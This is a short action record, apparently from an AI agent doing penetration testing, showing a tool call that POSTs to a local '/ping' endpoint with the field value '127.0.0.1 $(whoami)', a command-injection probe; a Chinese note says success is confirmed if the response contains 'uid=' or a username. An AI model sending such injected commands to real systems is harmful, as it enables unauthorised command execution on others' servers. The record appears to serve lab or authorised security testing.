# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 响应含 uid= 或用户名则确认","directly_call_identifier":"inject_whoami_subshell","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"ip_address=127.0.0.1 $(whoami)","show-request":"no","timeout":10,"url":"http://127.0.0.1:32861/ping"}}
```

